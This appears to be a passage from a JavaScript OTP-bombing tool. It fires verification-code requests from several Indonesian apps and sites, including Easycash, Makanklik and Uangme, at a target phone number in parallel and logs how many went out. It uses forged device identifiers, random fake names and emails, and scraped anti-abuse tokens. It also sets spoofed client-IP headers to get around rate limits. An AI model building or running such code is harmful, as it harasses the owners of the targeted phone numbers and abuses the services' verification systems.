                            'Host': 'api.easycash.id',
                            'Yqg-Platform-Package_name': 'com.fintopia.idnEasycash.google',
                            'Operationsysbuild': 'Build/PD1A.180720.030',
                            'Adjustid': generateUUID().replace(/-/g, ''),
                            'Platformtype': 'ANDROID',
                            'Appsflyerid': appsflyerId,
                            'Locale': 'in_ID',
                            'User-Agent': randomUserAgent,
                            'Yqg-Platform-Device-Token': randomDeviceToken,
                            'Yqg-Platform-Terminal-Info': JSON.stringify({
                                activity: 'default', appChannel: 'fintopia', appName: 'easycash', appType: 'android',
                                appVersion: '38713', deviceKey: randomDeviceToken, idfa: '', lang: 'java',
                                productName: 'easycash_android', productType: 'easycash', subAppChannel: 'default',
                                systemVersion: '9', terminalType: 'app'
                            }),
                            'Appinstanceid': generateUUID().replace(/-/g, ''),
                            'Yqg-Platform-Language': 'id',
                            'App-Current-Open-Time': String(Date.now()),
                            'Clienttype': 'NATIVE_ANDROID',
                            'Channel': 'EASYCASH_GOOGLEPLAY_ID',
                            'Build': '38713',
                            'Yqg-Platform-Sdk-Type': 'IDN_YQD',
                            'Yqg-Platform-Firebase-Token': `frmxodRAQtKeiiXdgFChwR:APA91b${randomHex(100)}`,
                            'Content-Type': 'application/x-www-form-urlencoded'
                        },
                        body: body.toString()
                    });
                }, (data) => data?.status?.code === 0 && data?.body === true)
            },

            // // GRITERO
            // {
            //     name: 'GRITERO',
            //     handler: createApiHandler(async () => {
            //         let cleanPhoneNumber = cleanPhone.replace(/\D/g, '');
            //         // Format ke 628xxx (tanpa 0)
            //         if (cleanPhoneNumber.startsWith('0')) {
            //             cleanPhoneNumber = '62' + cleanPhoneNumber.substring(1);
            //         }
            //         if (!cleanPhoneNumber.startsWith('62')) {
            //             cleanPhoneNumber = '62' + cleanPhoneNumber;
            //         }

            //         // Random data untuk register
            //         const firstNames = ['Adit', 'Budi', 'Andi', 'Siti', 'Rini', 'Agus', 'Dewi', 'Joko', 'Rina', 'Bayu'];
            //         const lastNames = ['Sahputra', 'Pratama', 'Wijaya', 'Kusuma', 'Saputra', 'Wibowo', 'Utami', 'Nugroho'];
            //         const firstName = firstNames[Math.floor(Math.random() * firstNames.length)];
            //         const lastName = lastNames[Math.floor(Math.random() * lastNames.length)];
            //         const fullName = `${firstName} ${lastName}`;
            //         const randomNum = Math.floor(Math.random() * 9000 + 1000);
            //         const email = `${firstName.toLowerCase()}${lastName.toLowerCase()}${randomNum}@gmail.com`;

            //         const xid = Math.floor(Math.random() * 2000000000);

            //         return fetchApi('https://gateway.gritero.com/v1/auth/registration/whatsapp/send-otp?langcode=id', {
            //             method: 'POST',
            //             headers: {
            //                 'accept': '*/*',
            //                 'accept-language': getRandomAcceptLanguage(),
            //                 'content-type': 'application/json',
            //                 'cache-control': 'no-cache',
            //                 'langcode': 'id',
            //                 'origin': 'https://gritero.com',
            //                 'referer': 'https://gritero.com/',
            //                 'sec-ch-ua': profile.secChUa,
            //                 'sec-ch-ua-mobile': '?1',
            //                 'sec-ch-ua-platform': '"Android"',
            //                 'user-agent': profile.userAgent,
            //                 'source': 'ocistok',
            //                 'xid': xid.toString()
            //             },
            //             body: JSON.stringify({
            //                 nama_lengkap: fullName,
            //                 telepon: cleanPhoneNumber,
            //                 email: email
            //             })
            //         });
            //     }, (data) => data?.status === 200)
            // },

            // // MENGANTAR
            // {
            //     name: 'MENGANTAR',
            //     handler: createApiHandler(async () => {
            //         let cleanPhoneNumber = cleanPhone.replace(/\D/g, '');
            //         // Format ke 08xxx
            //         if (cleanPhoneNumber.startsWith('62')) {
            //             cleanPhoneNumber = '0' + cleanPhoneNumber.substring(2);
            //         }
            //         if (!cleanPhoneNumber.startsWith('0')) {
            //             cleanPhoneNumber = '0' + cleanPhoneNumber;
            //         }

            //         // Random data
            //         const firstNames = ['Adit', 'Budi', 'Andi', 'Siti', 'Rini', 'Agus', 'Dewi', 'Joko', 'Rina', 'Bayu'];
            //         const lastNames = ['Sahputra', 'Pratama', 'Wijaya', 'Kusuma', 'Saputra', 'Wibowo', 'Utami', 'Nugroho'];
            //         const firstName = firstNames[Math.floor(Math.random() * firstNames.length)];
            //         const lastName = lastNames[Math.floor(Math.random() * lastNames.length)];
            //         const fullName = `${firstName} ${lastName}`;
            //         const randomNum = Math.floor(Math.random() * 9000 + 1000);
            //         const email = `${firstName.toLowerCase()}${lastName.toLowerCase()}${randomNum}@gmail.com`;

            //         return fetchApi('https://app.mengantar.com/api/auth/send-verification-code', {
            //             method: 'POST',
            //             headers: {
            //                 'accept': 'application/json, text/plain, */*',
            //                 'accept-language': getRandomAcceptLanguage(),
            //                 'content-type': 'application/json;charset=UTF-8',
            //                 'origin': 'https://app.mengantar.com',
            //                 'referer': 'https://app.mengantar.com/register',
            //                 'sec-ch-ua': profile.secChUa,
            //                 'sec-ch-ua-mobile': '?1',
            //                 'sec-ch-ua-platform': '"Android"',
            //                 'user-agent': profile.userAgent
            //             },
            //             body: JSON.stringify({
            //                 subject: "register",
            //                 verificationType: "whatsapp",
            //                 language: "id",
            //                 name: fullName,
            //                 email: email,
            //                 phone: cleanPhoneNumber,
            //                 courier: "JNE"
            //             })
            //         });
            //     }, (data) => data?.success === true)
            // },

            // // DOKTERIN.ID
            // {
            //     name: 'DOKTERIN.ID',
            //     handler: createApiHandler(async () => {
            //         let cleanPhoneNumber = cleanPhone.replace(/\D/g, '');
            //         if (!cleanPhoneNumber.startsWith('62')) {
            //             cleanPhoneNumber = '62' + cleanPhoneNumber;
            //         }


            //         // Random device & platform (hanya jika diperlukan)
            //         const devices = ['Blink', 'Chrome', 'Firefox', 'Safari', 'Edge'];
            //         const platforms = ['web', 'android', 'ios'];
            //         const device = devices[Math.floor(Math.random() * devices.length)];
            //         const platform = platforms[Math.floor(Math.random() * platforms.length)];

            //         // Random session ID (32 karakter hex)
            //         const sessionId = Array.from({ length: 32 }, () =>
            //             '0123456789abcdef' [Math.floor(Math.random() * 16)]
            //         ).join('');

            //         // X-API-Platform base64 encoded
            //         const apiPlatformData = {
            //             app_version: "1.0.0",
            //             platform: platform,
            //             manufacturer: device,
            //             product: "Chrome",
            //             description: `Chrome 149.0.0.0 on Linux 64-bit`,
            //             timezone: "Asia/Jakarta"
            //         };
            //         const apiPlatform = typeof btoa === 'function' ?
            //             btoa(JSON.stringify(apiPlatformData)) :
            //             Buffer.from(JSON.stringify(apiPlatformData)).toString('base64');

            //         return fetchApi('https://api.dokterin.id/user/v1/users/login', {
            //             method: 'POST',
            //             headers: {
            //                 'accept': '*/*',
            //                 'accept-language': getRandomAcceptLanguage(),
            //                 'content-type': 'application/json, application/json',
            //                 'origin': 'https://partner.dokterin.co.id',
            //                 'referer': 'https://partner.dokterin.co.id/',
            //                 'sec-ch-ua': '"Google Chrome";v="149", "Chromium";v="149", "Not)A;Brand";v="24"',
            //                 'sec-ch-ua-mobile': '?0',
            //                 'sec-ch-ua-platform': '"Linux"',
            //                 'user-agent': profile.userAgent,
            //                 'x-api-platform': apiPlatform,
            //                 'x-session-id': sessionId
            //             },
            //             body: JSON.stringify({
            //                 phone: cleanPhoneNumber,
            //                 tnc_accept: true,
            //                 device: device,
            //                 platform: platform,
            //                 host: 'https://partner.dokterin.co.id'
            //             })
            //         });
            //     }, (data) => {
            //         return data?.meta?.code === 1000;
            //     })
            // },

            // MAKANKLIK
            {
                name: 'MAKANKLIK',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    let formattedPhone;
                    if (raw.startsWith('62')) {
                        formattedPhone = '0' + raw.substring(2);
                    } else if (raw.startsWith('0')) {
                        formattedPhone = raw;
                    } else {
                        formattedPhone = '0' + raw;
                    }

                    let cookieJar = '';
                    let sendToken = '';

                    const updateCookies = (resp) => {
                        cookieJar = parseCookies(resp, cookieJar, true);
                    };

                    const getCookieString = () => cookieJar;

                    const homeResp = await fetchApi('https://member.makanklik.com/', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(homeResp);

                    const html = await homeResp.text();
                    let match = html.match(/var code\s*=\s*"([^"]+)"/);
                    if (!match) match = html.match(/var\s+code\s*=\s*["']([^"']+)["']/);
                    if (!match) match = html.match(/_send\s*=\s*["']([^"']+)["']/);

                    sendToken = match ? match[1] : '13af1dfaa683d80d1e65925e5620636e42defdae3a8e8d783d06f2ec9aa912b1';

                    const postHeaders = {
                        'accept': '*/*',
                        'accept-language': getRandomAcceptLanguage(),
                        'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                        'origin': 'https://member.makanklik.com',
                        'referer': 'https://member.makanklik.com/',
                        'user-agent': profile.userAgent,
                        'x-requested-with': 'XMLHttpRequest',
                        'cookie': getCookieString()
                    };

                    const data = new URLSearchParams({
                        '_phone': formattedPhone,
                        '_send': sendToken
                    });

                    return fetchApi('https://member.makanklik.com/data/get_data?func=reqOTPMiscall', {
                        method: 'POST',
                        headers: postHeaders,
                        body: data.toString()
                    });
                }, (data) => data?.status === 'ok')
            },

            // UANGME
            {
                name: 'UANGME',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('0')) {
                        raw = raw.substring(1);
                    } else if (raw.startsWith('62')) {
                        raw = raw.substring(2);
                    }

                    const randomIP = () => {
                        return `${Math.floor(Math.random()*255)+1}.${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*255)}`;
                    };
                    const randomXFF = () => {
                        const count = Math.floor(Math.random() * 3) + 1;
                        const ips = [];
                        for (let i = 0; i < count; i++) ips.push(randomIP());
                        return ips.join(', ');
                    };

                    const spoofIP = randomIP();
                    const xff = randomXFF();

                    const brands = ['samsung', 'xiaomi', 'oppo', 'vivo', 'realme', 'google', 'oneplus', 'huawei'];
                    const models = ['SM-G998B', 'M2006C3MG', 'CPH2025', 'V2045', 'RMX2020', 'Pixel 5', 'OnePlus 9', 'M2012K11AG'];
                    const brand = brands[Math.floor(Math.random() * brands.length)];
                    const model = models[Math.floor(Math.random() * models.length)];
                    const androidId = Array.from({length: 16}, () => '0123456789abcdef'[Math.floor(Math.random() * 16)]).join('');
                    const gaid = Array.from({length: 36}, () => '0123456789abcdef-'[Math.floor(Math.random() * 17)]).join('');
                    const fcmRegId = Array.from({length: 150}, () => '0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz-_'[Math.floor(Math.random() * 64)]).join('');
                    const dfp = Array.from({length: 32}, () => '0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz'[Math.floor(Math.random() * 62)]).join('');
                    const aid = Array.from({length: 16}, () => '0123456789abcdef'[Math.floor(Math.random() * 16)]).join('');
                    const timestamp = Date.now();

                    return fetchApi(`https://api.uangme.com/api/v2/sms_code?phone=${raw}&scene_type=login&send_type=wp`, {
                        method: 'GET',
                        headers: {
                            'Host': 'api.uangme.com',
                            'country': String(Math.floor(Math.random() * 200) + 300),
                            'os': '1',
                            'app_version': '400003',
                            'ns': Math.random() > 0.5 ? 'wifi' : 'mobile',
                            'gaid': gaid,
                            'tz': 'Asia%2FJakarta',
                            'fcm_reg_id': fcmRegId,
                            'version': '29',
                            'dfp': dfp,
                            'v': '1',
                            'lan': 'in_ID',
                            'model': model,
                            'android_id': androidId,
                            'brand': brand,
                            'aid': aid,
                            'timestamp': String(timestamp),
                            'User-Agent': 'okhttp/3.12.1',
                            'X-Forwarded-For': xff,
                            'X-Real-IP': spoofIP,
                            'X-Client-IP': spoofIP,
                            'CF-Connecting-IP': spoofIP,
                            'True-Client-IP': spoofIP,
                            'X-Originating-IP': spoofIP,
                            'X-Remote-IP': spoofIP,
                            'X-Remote-Addr': spoofIP
                        }
                    });
                }, (data) => data?.code === '200')
            },
        ]
    };

    const selectedApis = apiLists[type] || apiLists.otp;
    const results = await Promise.allSettled(selectedApis.map(api => api.handler()));

    let sentCount = 0;
    let failCount = 0;

    for (const result of results) {
        if (result.status === 'fulfilled' && result.value.success) {
            sentCount += result.value.sent;
            failCount += result.value.fail;
        } else {
            failCount += 1;
        }
    }

    console.log(`[✅] [OTP] ${username} : (${type}) > ${cleanPhone} | ${sentCount}/${sentCount + failCount}`);
    return { sentCount, failCount };
};

    // const selectedApis = apiLists[type] || apiLists.otp;
    // const results = [];

    // for (let i = 0; i < selectedApis.length; i++) {
    //     const api = selectedApis[i];
    //     const apiStart = nowTime();

    //     try {
    //         const result = await api.handler();
    //         results.push({ status: 'fulfilled', value: result });
    //     } catch (err) {
    //         results.push({ status: 'rejected', reason: err });
    //     }
    // }

    // let sentCount = 0;
    // let failCount = 0;

    // for (const result of results) {
    //     if (result.status === 'fulfilled' && result.value.success) {
    //         sentCount += result.value.sent;
    //         failCount += result.value.fail;
    //     } else {
    //         failCount += 1;
    //     }
    // }